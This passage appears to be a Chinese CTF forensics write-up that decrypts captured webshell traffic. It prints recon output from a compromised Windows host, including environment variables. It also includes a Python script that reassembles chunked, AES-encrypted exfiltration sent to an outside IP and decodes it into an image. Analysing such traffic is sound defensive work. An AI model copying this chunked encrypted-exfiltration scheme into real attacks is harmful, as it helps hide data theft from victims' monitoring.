Njc4MWVkNjNmZjNkMGM1YTg5NjA1NzNjODIxZjI5M2NmM2Y1OWQ2Nzg2NzE2NDVkNDBhNzJjOWVkM2JiY2NkMjlhZDQwZjc1NGVmMTFiNzdiMDMzZjgzMzg4ODhhMzAwODBmN2RmYjI0MjI0MWJmMWZhZTZlNGNkOTAzZTNjMjU3NDU3ODQ2ZWNlNWJiOWMxOTBlZTlmYzM2N2Y3MjhkYWFkYWJmYWJmOTI5ZTc1YzdkYjdlMTExYTMyOTE5YzBl
Njc4MWVkNjNmZjNkMGM1YTg5NjA1NzNjODIxZjI5M2NjMzljODM0ZTVjM2E3M2I0ZTYwMjUwNzg2MjMwOTE0ZmVjZGU5N2U3N2RkNzIwMzA3NDczNmQwZWRjYmFmZGY5NmY4MDAyMGJmOWZmMDYyNTdiZTE0MTViOGZjY2M1OTg4ZTQ4MDg5ZDkzNmI2MmJjODVkNzhmYmNmNjUwMjRkOWJjY2I4YWE5YmRlMDZiYjk2ZjE1N2IxMDM5Y2NkM2MzYzExOWQzZDg2MjNkNmQ0ZGE5NjIyNWRmMzQ3ZWUwNTJkYTg0NmVjMGYxZDJkZjg2YmM1MmI5ODY4ZDBkN2ZhMA==
Njc4MWVkNjNmZjNkMGM1YTg5NjA1NzNjODIxZjI5M2MwOWJmNDg3ZWQ5OTFhM2FhNTQ3YThiNmY2ZDllM2I5NmIzNmJhMDQ5MzAwMjM5MGRhNmE5ZDJmOWU1MmRjM2U1MWQzM2Y2ZTZhZjliOThkNjNiZTc4ZGUxYTY4YTlhNzY5ZWFjMTllODExMGYwOTM0MjMyNTAwZGI3ZTI2ZmE3ODE1MmZiNThkYjk1NTA1NGRkOGQ3MDM3ZmExOWZiM2FhOGY3OTVhODkzMTUwNTJiZTExNWE0YmZkNGU5N2Y0NzZhZjg2NjQyNjFjM2E5NzNhMWE3OTdjN2JjZTdlMjI2Zg==
Njc4MWVkNjNmZjNkMGM1YTg5NjA1NzNjODIxZjI5M2MwMWVhOTY3ZTg2NzExMTU2MjgwZGEyZjNlZDA5YzQ1ZWE5ZTcwZDBjNjAyOGY4NDcyYmViZDRhMzA0YmZiMTE5NGUwYjM5MTYwNzRmYTlhYWRhMjUyODQ3MGYzYmZkYzliZWYxOWJiNzQ2Yjk2ZDk5MDVkYmQyYWVjNTZiYjk0ZTQzY2RiYTdhZDI0Mjg4MGVmNTFiNjhjMGZjMjZlZGJmMzM0MmQ1MGRiOGExMjA3ODMwMWY3N2RhNmQwODk2ZGNmM2Q4OGRmYjg4YjFmM2MyMmMxOGRkZmJiMjcwOGU0ZjY1YTZhYTVkMmYzY2RjZWQ5NDljZjAxZWM0NjcyZDIxYWJhZGZjNjZkODM5OGM1NDM0YmE1OWE5ZjVlOTliNmU4OTUwMjQ1MTQyZDliYWFhZjc3ZDM5Y2EwZTc4NTM3ZGI1ZmQ5NjI3M2RmYmY2YjY2NTUzYzkyNDZlMWMyODNiMzMwZmRlYWNjNDhlNThjYmM1ZWQ2ODNlZWZlYzZiOTdhYWEyZDM2OGZmNDE1YjQ3YTliZDNjOTNkMDQwM2MxNGRmOWRiNDY1YzU3ZWMzNTJjNDQyYjg4N2NhOTA0NGFmYWUzYWQ3ODQxMWUyN2I3MTY1ZjNkZWQ3ODY4MzNkODgyNDg4MmU5N2RmOGQ5N2YwOGE3Y2I4OTk1MTE2NGM1ZGVhNmM4ZTdlNGU4ZTk1NTEzYWY1NTFiNmUwYTU2ZTFlMWQ0ZGY4Nzk2MDFmNDBjZWVjZmViOTA3OWNiZjA2MjY0ZTBiYjhhNTVmNjE4NzU1MjU1ZjZiOTcwNjdlMWE4ODdjMzk4OWE1OWMxODY2NWY3Njk4MTM5NTc4Mjc4ODA2M2UwOGUxZmVkZjkyZjJjZjZmNGUzNjNhNmRmZjM3MDkyY2NmM2RiM2UyMmZhYzI5ZTA1ODFlZTZmOTQ3NjMyZmIwYmQ2M2MyZmUwYzVlZmIzZTc3YjJjMGNjMGVlOTAzMzM2NWNlNTlhMTA2MzcwYzBkMWI0NGExMzJjYzI3MWI1NzZhNzY0MmYwYTVlMDgxMmUxZDQ0Mzg4NmRmNGY1NzE4ZDAxMmVmMWE5OTdkNWMwYzRmOGVlYzVkZTEzY2MwMTQxNjIxNTdiNmFjNDI0OGY2Yzg0NGQ3ZTAxMjIwYTJmZGJjNGY2NWJiMmFhMDg0MWY1YWJjMDRlMGUwNGUxZTRkYjBkMjRmZGQ0MDZmNDk0ZTgxZTIzYzIzZGYxMGI5ZmFkZjg3NTk4ZTYxODI5Y2ZmNTcxODgyNDg0NDMyNjU4ZjBjODg3M2E4ZDI3MTBhZWZmNjk1ZjY3NzY5MjhjYmNmZjQ0NzkyYTgxMWFmMTU0Y2NmNmIwMzU4MjFmNjg3Njg2YmQ2Nzg4NzE4MGUxMzJjMjhiNzJhNmNkZGI0ZTU3MTExNDdkMTJhZmUzYzk0YWI5MjMwOGE0YmI2ZjVjYTRjNzllZjUxMzgzMzJhOWQ1MDI1YzdkOGRhYjUwMDljMjJjZTY1NjRhNTg4OWI5YTA4MGMzNzY4NzllOWI5ZDg0ODI3NTI3Y2EwYWMxZjRmNWM2OTM5ZDdjY2Q1YjA5NTAyMDNiYjFiZjAwN2M5YjIwMDRlMDBmNjFiYzIzNmU2MTUyNmEzMmI1NTFjM2JhMGNlNzE0NzkwMmQzNjIyOGY2ODEyYjFlYTM4ZGVmOTk2OGM4NGRkNjdlMzY5NjkwNjI0ZjI0YmNhYzcyMGRjYTViZWViYjhkOTc0MzA0OGU3MzFlMmM4YjdkMzI5ZDNjMWRmMmVlYWEyMmVhOTBiYTBjZmJlOTI3ZWVlNzg3YTMyOTQxZTFiMDAxMWFjZmYxM2U4ZTI2MjMxYWIwMGVjOTk4MjZjYjA1MGE1OWY3YTIxNGQ0M2I1OWFhNDgyODQ1ZTg0YmRhNzgyY2E2YjNlNTE5Yjg4YWU3YWM2ZjgyZGU1MWQ2MTcwOWVjZGJjY2JlNmFiYTU4YmFjODAzYjFjYmJjOGEwZGM5OGY2OGUyZjA5ZTJhMDYyYzY0ZTNkYzRlNjhkMzE1YWM0YjFhNDAwYzYyNDE5YTg4NTBhNTEyMDc5NTQyM2FiOWRmZjgxNWI3NDg1ZTY4YmNiMTBmODI0NWFjODJlZjJlODBlYzNmZTMxNzI0ZDVlZDU4NTgxMDdlN2UwOGRlYjAzMWM0ZWVjOTdlNjkwMjAxYzgwMmMxYjA0MGQyYWRhMmEwMjVmNTJmOGY3ODQ4M2RjYzcxMjVjYmNhYjc1OWJmMzdkMGY1MzJhOGRmMzZlOGZjODJhMTlmMjQ3ZDg5Nzk3MTIxYzdiNmZlOTg2MmVjOTJiNmFhM2ZjYTU0NjdiM2Q2M2U3MmI0YjE5N2Y2NWVkY2M5MTg1MmQzY2NkZGE2MWUyODE3YWFhNTMwZjQyMzM3ZjlhMTc2YWIwOTgxOWVlYzJiY2Q2NDE0ZTQ3Njc5MWRhZTBkODg3NDFmMGU4ZjY1Y2I5NGY2NjFjNjc5ZTZlMjQ2YWIyYzQ3Njg3ZTA4NzhkNDZhZDYzMGUxMGYzNTNiYzJhNTZmZmFiNDlkNTk4YTA1OTg0MjljNWMyZDJkZjAyMDY4ODU4ZDgzZjgxOGRjOTVhNGFjZTY4MjNhMDJmZmQ3ZDY2MWViNzBlNWM2OThhNTNkZGU5NGU4NzIzM2M0MjQ4YjhlMDQ2M2MzMDFlNWZlMGI1MDI5Mzg1NDI4MTIwZDU4N2E2ZjhlMDdmNmQ2ZDBmZjgzNTcxYjI1NDVkMmFhZmEzNmJhZjk4OWE0NWQ2Nzg2YmU4MzM4YmQyOTA2YmY1Mzk0NTEzZTc0NjEzYWE0MzhhM2FhNTVhODU3NDY4ZWY0YThlOGY1ZjQwZWNjZmI5MzdjNmYyMTIwZDZlYjZhZWFmZWU5YTExOTBkYWU5YTY1MjY5M2I4MWZmNjdkZWMwODc5YjEwZTNhNmIyOWIxM2NlNGMwYTgwMzFmZTcyZTJiNmExODFjMDVlZTAwNDY1NTk5MzBhZjc3NGMwYjY2NmU5YzJiZWFmNTMzNTI2ZDZiZTM0NjEwNDI3MjZlZjI4MTg3NGZjZDFlMzY0MjRjNGEwYTUyNTZhZWYwZTQxYTA5OTA0MWU4OGJlNDUwNGU1YjY1ZDA1Y2U0ODNhYmY4OTM2OTlkN2E1Y2U2M2E3ZGU4NjYyN2FkMGY3OTg5NGViMjkwMzhjYjIxMTRjMzVjOWFiZTc5ZGI4MWNmYTE4NzZmZDFlYzFjMTE5YTYxMjg1YWVmMjE0MDEzYzdmYjhiZWM4MWI2ZWMwNGFiOWUxN2JiMjkwMzU0NWFjN2Q5MjI0NWViYTZkNjQ1ODhhNTZlMjg4MTMwZDFiMmI4NGU5YmRjMGRjZGUyNDczMWI3YjcxODFkMzhmMDlmYmZhMWZiZWJhZDE3NDFkYTJmODgxNmVlNDMyYTUwODY0YzVlNzJhMGU4ZGE4Y2JkZDIzZDc3OTY3ODc0OTg0NmU4NGJlOWFmYTJiNjY2OTUwNmMxODUwNWI2ZjllNDlmOGEzMTc2NGIxZDgyMWM2NDNmNjVlMzU2ZTM1OGM1NGM4NDU5YjE3NDBkZTJiNjI2MDc0NGNiMWJjMzRlMDBlM2E3ODRjNTA5NjEzYzQwMTIyNGQ0MTczZTI2YTVmNmE5ZmM5N2Q1ZjlkODA0OWIyN2E0ODFhN2FiMTlkYTIwYjU4YjU0NjQxMmQ2YjRjYmE5ODVlYmYzOGRhZGIzMGU3NzQ2ZjlkZTg2ZGI5N2Y5Yjk4YzQyZTU0OTA2YjE4YTIyZjM1MjliOGY0OGM5ZDk4MTY1OTUwOTE0NGM2ZmJiZmNiZTQxODZmODU5NzBiNTIzYzc3Nzg4YjM1YjFmZDQwZGI3NTQ5ZjY4YjI2Zjc3Njk2YzYxZTBiMjM4NDkyODc0NTEyZGI5OTAzYWM1YWRkZGQyOGQ4ZDA4OGMzNDYwZjYyMDNiNmMyZjA5ZjYyMmJkM2ZiZGVhZWM3MjhmYTFhYjU0MWVlNGJlN2NmMTA4M2Y4YTFkY2Y3MDM4NDIwMWE0NDY4MzcxZGYyOGZjYmNlYTRjMTU0MDJlMzY2MzU4MTI4MGNhZGIwZDVlMTJjODYwYzI1ODcwMjhiNGMwNzAxZGJhMjVlY2U4MDZjMmE5YjYyY2UwNmZhOTFmZDkyMmE3ZDhjZGRlOWVhMWEzNWUwYTdhYjQzODA2NGM5OGNlNmNmNjkxNTM1YTc1YmY5YzQ1MDViOGY0ODA2ODgzNjdlNjk1Y2UzYTVjOTViMDZlZjUzYjllYTM5Y2M5ZTA0ZTE2MTFmMWQ0ZjE4YmIzMjU3NTVmZDY3OTIyMTc3ODc1M2ZjZDBiMThhN2Y1MjY2YWFhNTAyYzJiMmU2MzUwYWYzNGM5NThhMjI2NDY2ZWE1NmFkNGFlNzZkYzcxYWY1YWUwNDI0ODk1YmU2MTFiODhjNGQyOGFjN2UwNDdmN2RlMzM1N2VkYWU0M2ZkYTIwNTFiOWNjMzNmNGIyZjYwOTI1MzRmMzM2YjdhNTA3OWFkNWJhYzVmMGZjNDdmZWIxMmE0NzA2NDcyMmY4ZjA3NjU5MjNhMzJmYWU2YjliMmJkM2JhYWVmZWQ2NjM1Zjc0ZGIwMDRiYmU3NTk5YjQ2OTAxMTg4YjBiNzVjNGM2ZDFmZTA1Y2ZlZTBiNTgzNzJlNTBhNzdlYTI0MDMxMmVlYWNhYzc0NTRjNGFmNTA4ZTczMmJlYmVhNDE2NDFiYWFjMzdmYTc5NzYxMzBkZGI3ZmE2YTQ3NTQxZDdmMGZkZGZiYmQ0MjEyMWIwOWI5NjZiYTAyY2JlOTM5Y2Q2M2E3M2FiNjM0ODdiNGVhMjhmYTgyNGYxODM2ZjBmNDNjNDg4MjQ5YTlhZTllMWYwNjAzMjViZTkxZGRkNjdmZTZmOTBiMGRlZjgxNTQxNTA2YTc1ZDhlMzA2NDdmNDQ1YWE1OTZjYzk4MmY3MWIxYjUwNTYzYjVjOGE0ZTY1NDBjNzg0NWNlMjcwNTAwODA2NjYxNTY4ODU1NzE3NzVlNzBmMTkyMWM3OGY0MDE2MzJhNWM1ODEyZDZjNWEzYjQ2OGNiNjZhODNhOTE3NzA0OTdmZmZhZWJkYWYxNDBlYzZlNjVjYjM3ODU4NWE5NjM4MmI5OTY2YTZjODg1ZWRlZTY2N2Q0NjM2MmYyMGFlODk0YzQ5YmQxMmVmYjRmOTY2YjMwZjRlNjc2Yzc3YTBiNGJkN2I5OThkMWMyZDRhZGQ3ZmNkOTk4ZDhkYzhhNTg0MGQyMTc0ZTMxODZkOTA4N2QyNWQwNzM0NjkxNDgxYzdlMzE0OGRiMjZkNjliYTI2ZGRmNTRjNWU5MDYwZDg0OWE5NDkxNWU4Yzc4NmYwYTk5ZTJlZjBjZWJjYzRiNGNiYTM0NThiZmU1NzJkMTM2YTg2YzgzYzMwZmIzODI3MjE4MTM0MmY1NDA1ZjIxMDVlZDkxNjJhYmI2YjZiNGYzZDI0ZWYwNzQ4ZDEzOGJiZjU3ZTk2YzE5Y2UxMWJiMTk1YTU4NWU2YjVjMjNhOWJlYjYzMDg2ODAwZmIyMjZmMWYyYjUzMzQ4ZDk3OTI2ZTA5OThmMGQwYzI1N2NhYzg2NTk0NTFlYjQ2NWY4ZmFhNjEzOWU1ZjdjYTA1OTY5MGMzNTJjMDlkMmI1NjdiZjcxZGJhOWM2OTQ0MmE5NTNmZjRmZjhjYjJkMTFmMzk3MDA4Yjk5MzNhZDQyMDVmYjdiZDk5OWFmMDg4NGQ3ODRhMDAzYzEzZjU5NmJhMDk3ZDBkZjlmY2NmZjIyNTkxZDVmYzU4OGFhZmJmNWEyMmQ1MjgyMzI1NzI2OTVmNjNjNzNhM2VjNzY5MzYzN2RmYjVkOGY1OWU2NTZlMmFmZThiNDVhZWY4M2M0ZThlMzE4ZTU4MGY=
Njc4MWVkNjNmZjNkMGM1YTg5NjA1NzNjODIxZjI5M2NmMTQyM2Q4YzQ3MmFkYzAyMTIwZDk3ZjgxYjAzYzkzMTBiNDFlZjQ1Y2NmMTkzNTkwYzc1MjBjN2E3MGQ4MTAwZmIzY2FiYzE0OWMwZDQxMWNlZDhlYzBmNjk2MjZmNDNmNmVjZDAxZGU5YTU0OTBhM2IyOTE4ZjU1ZWRkMTc2MjQ5OTY5MDg2NGNmNTc1NTU3ODRhYjRmZDljMjJhMzFm
```

询问AI第一段密文经过了什么加密，得知第一层加密base64,然后是16进制，最后是AES加密。

![image-20251204215308645](./images/10.webp)

解密得到：

![image-20251204215643067](./images/11.webp)

直接拿原文去解密：

```bash
{"outputChannel":"o-27kgboxah4l","result":"desktop-eo5qi9p\\dell","timestamp":1763185539163}Ä²>²10Ø3¢!mNÜÏ:"o-7px87l7ja52","result":"C:\\Users\\dell\\Desktop\\Microsoft VS Code","timestamp":1763185550520}³ªÍR|rrÅ¶ññ@oa:"o-8hpo9uozrus","result":"Changed directory to C:\\Users\\dell\\Desktop","timestamp":1763185563172}Æ +¿:ÎcL²32®:"o-lbgp59stp4","result":"{\n  \"ALLUSERSPROFILE\": \"C:\\\\ProgramData\",\n  \"APPDATA\": \"C:\\\\Users\\\\dell\\\\AppData\\\\Roaming\",\n  \"CommonProgramFiles\": \"C:\\\\Program Files\\\\Common Files\",\n  \"CommonProgramFiles(x86)\": \"C:\\\\Program Files (x86)\\\\Common Files\",\n  \"CommonProgramW6432\": \"C:\\\\Program Files\\\\Common Files\",\n  \"COMPUTERNAME\": \"DESKTOP-EO5QI9P\",\n  \"ComSpec\": \"C:\\\\Windows\\\\system32\\\\cmd.exe\",\n  \"DriverData\": \"C:\\\\Windows\\\\System32\\\\Drivers\\\\DriverData\",\n  \"HOMEDRIVE\": \"C:\",\n  \"HOMEPATH\": \"\\\\Users\\\\dell\",\n  \"LOCALAPPDATA\": \"C:\\\\Users\\\\dell\\\\AppData\\\\Local\",\n  \"LOGONSERVER\": \"\\\\\\\\DESKTOP-EO5QI9P\",\n  \"NUMBER_OF_PROCESSORS\": \"2\",\n  \"ORIGINAL_XDG_CURRENT_DESKTOP\": \"undefined\",\n  \"OS\": \"Windows_NT\",\n  \"Path\": \"C:\\\\Windows\\\\system32;C:\\\\Windows;C:\\\\Windows\\\\System32\\\\Wbem;C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\;C:\\\\Windows\\\\System32\\\\OpenSSH\\\\;C:\\\\Users\\\\dell\\\\AppData\\\\Local\\\\Microsoft\\\\WindowsApps;\",\n  \"PATHEXT\": \".COM;.EXE;.BAT;.CMD;.VBS;.VBE;.JS;.JSE;.WSF;.WSH;.MSC\",\n  \"PROCESSOR_ARCHITECTURE\": \"AMD64\",\n  \"PROCESSOR_IDENTIFIER\": \"Intel64 Family 6 Model 191 Stepping 2, GenuineIntel\",\n  \"PROCESSOR_LEVEL\": \"6\",\n  \"PROCESSOR_REVISION\": \"bf02\",\n  \"ProgramData\": \"C:\\\\ProgramData\",\n  \"ProgramFiles\": \"C:\\\\Program Files\",\n  \"ProgramFiles(x86)\": \"C:\\\\Program Files (x86)\",\n  \"ProgramW6432\": \"C:\\\\Program Files\",\n  \"PSModulePath\": \"C:\\\\Program Files\\\\WindowsPowerShell\\\\Modules;C:\\\\Windows\\\\system32\\\\WindowsPowerShell\\\\v1.0\\\\Modules\",\n  \"PUBLIC\": \"C:\\\\Users\\\\Public\",\n  \"SESSIONNAME\": \"Console\",\n  \"SystemDrive\": \"C:\",\n  \"SystemRoot\": \"C:\\\\Windows\",\n  \"TEMP\": \"C:\\\\Users\\\\dell\\\\AppData\\\\Local\\\\Temp\",\n  \"TMP\": \"C:\\\\Users\\\\dell\\\\AppData\\\\Local\\\\Temp\",\n  \"USERDOMAIN\": \"DESKTOP-EO5QI9P\",\n  \"USERDOMAIN_ROAMINGPROFILE\": \"DESKTOP-EO5QI9P\",\n  \"USERNAME\": \"dell\",\n  \"USERPROFILE\": \"C:\\\\Users\\\\dell\",\n  \"windir\": \"C:\\\\Windows\"\n}","timestamp":1763185574274}÷|ª']%èZØ~ùMÃHÎ:"o-57dl7fujisl","result":"127.0.0.1: 445","timestamp":1763185585787}
```

答案`Intel64 Family 6 Model 191 Stepping 2`

## chal4

在post /contact 中发现

![image-20251205140640285](./images/12.webp)

过滤2787流，即可找到，用脚本提取数据：

```python
import urllib.parse
from scapy.all import PcapReader, TCP, IP, Raw
import base64
import hashlib
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import re

# ================= 配置区域 =================
PCAP_FILE = "challenge.pcapng"
PASSWORD = "exploit"

# ===========================================

def get_key(password):
    return hashlib.md5(password.encode()).hexdigest()[:16].encode()

def decrypt_aes(ciphertext, key):
    try:
        cipher = AES.new(key, AES.MODE_ECB)
        # 尝试 unpad，如果失败则返回原始解密数据（有些图片格式对 padding 不敏感）
        return unpad(cipher.decrypt(ciphertext), AES.block_size)
    except:
        return AES.new(key, AES.MODE_ECB).decrypt(ciphertext)

def main():
    print(f"[*] 正在读取流量包: {PCAP_FILE} (模式: TCP流重组)")

    # 1. 简易流重组
    # 字典结构: { (src_ip, src_port): b"完整的数据流..." }
    tcp_streams = {}

    with PcapReader(PCAP_FILE) as pcap:
        for pkt in pcap:
            if pkt.haslayer(TCP) and pkt.haslayer(IP) and pkt.haslayer(Raw):
                src = pkt[IP].src
                dst = pkt[IP].dst
                sport = pkt[TCP].sport
                dport = pkt[TCP].dport
                payload = pkt[Raw].load

                # 只关心发给 Loki (106.52.166.133:10111) 的流量
                if dst == "106.52.166.133" and dport == 10111:
                    stream_key = (src, sport)
                    if stream_key not in tcp_streams:
                        tcp_streams[stream_key] = b""
                    tcp_streams[stream_key] += payload

    print(f"[*] 重组完成，共发现 {len(tcp_streams)} 个 TCP 流片段。正在解析 HTTP Body...")

    # 2. 从重组后的流中提取 message
    chunks = {}  # {index: data}

    # 正则表达式：匹配 message=...& 或者是 message=... (到结尾)
    # 考虑到数据包含 url 编码字符，使用非贪婪匹配
    # 注意：message 的值是 Base64，但也可能包含 URL 编码的字符 (%2B, %3D 等)

    for stream_key, stream_data in tcp_streams.items():
        try:
            # 将二进制流按 HTTP 请求分割 (POST /contact)
            # 这一步是为了防止一个长连接里发了多次请求
            requests = stream_data.split(b"POST /contact")

            for req in requests:
                if not req: continue

                # 寻找 HTTP Body 的开始 (\r\n\r\n)
                if b"\r\n\r\n" in req:
                    header, body = req.split(b"\r\n\r\n", 1)
                    body_str = body.decode('utf-8', errors='ignore')

                    # 解析参数
                    # 这是一个大字符串，直接用 urllib 解析
                    try:
                        params = urllib.parse.parse_qs(body_str)

                        if 'message' in params and 'chunkIndex' in params:
                            idx = int(params['chunkIndex'][0])
                            msg = params['message'][0]
                            # Godzilla 发送的空格有时会被解析错误，Base64里应该是 +
                            # parse_qs 已经处理了 %2B -> +，但为了保险，替换空格
                            msg = msg.replace(' ', '+')

                            print(f"[+] 提取成功: Stream {stream_key[1]} -> Chunk {idx} (长度: {len(msg)})")
                            chunks[idx] = msg
                    except Exception as e:
                        pass
        except Exception as e:
            print(f"[-] 处理流错误: {e}")

    if not chunks:
        print("[-] 依然未找到 message。请确认：")
        print("    1. 流量包文件名是否正确")
        print("    2. 目标 IP 是否是 106.52.166.133")
        return

    # 3. 拼接与解密
    print(f"\n[*] 正在拼接 {len(chunks)} 个分块...")
    full_b64 = ""
    for i in sorted(chunks.keys()):
        full_b64 += chunks[i]

    print(f"[*] 拼接后 Base64 总长度: {len(full_b64)}")

    # 保存一下拼接后的 Base64，以防万一
    with open("raw_message_b64.txt", "w") as f:
        f.write(full_b64)
    print("[*] 原始 Base64 已备份到 raw_message_b64.txt")

    try:
        encrypted_bytes = base64.b64decode(full_b64)
        key = get_key(PASSWORD)
        decrypted_data = decrypt_aes(encrypted_bytes, key)

        # 4. 识别文件头并保存
        ext = "bin"
        header = decrypted_data[:10]
        if header.startswith(b'\x89PNG'):
            ext = "png"
        elif header.startswith(b'\xff\xd8'):
            ext = "jpg"
        elif header.startswith(b'BM'):
            ext = "bmp"

        out_file = f"flag_result.{ext}"
        with open(out_file, "wb") as f:
            f.write(decrypted_data)

        print(f"\n[SUCCESS] 解密成功！图片已保存为: {out_file}")
        print("请打开图片查看 Challenge 4 的答案 (工具名称)。")

    except Exception as e:
        print(f"[-] 解密步骤出错: {e}")

if __name__ == "__main__":
    main()
```

得到txt原始数据，拿去解密得到：

```bash
{"outputChannel":"o-ynfqv9m6nx8","result":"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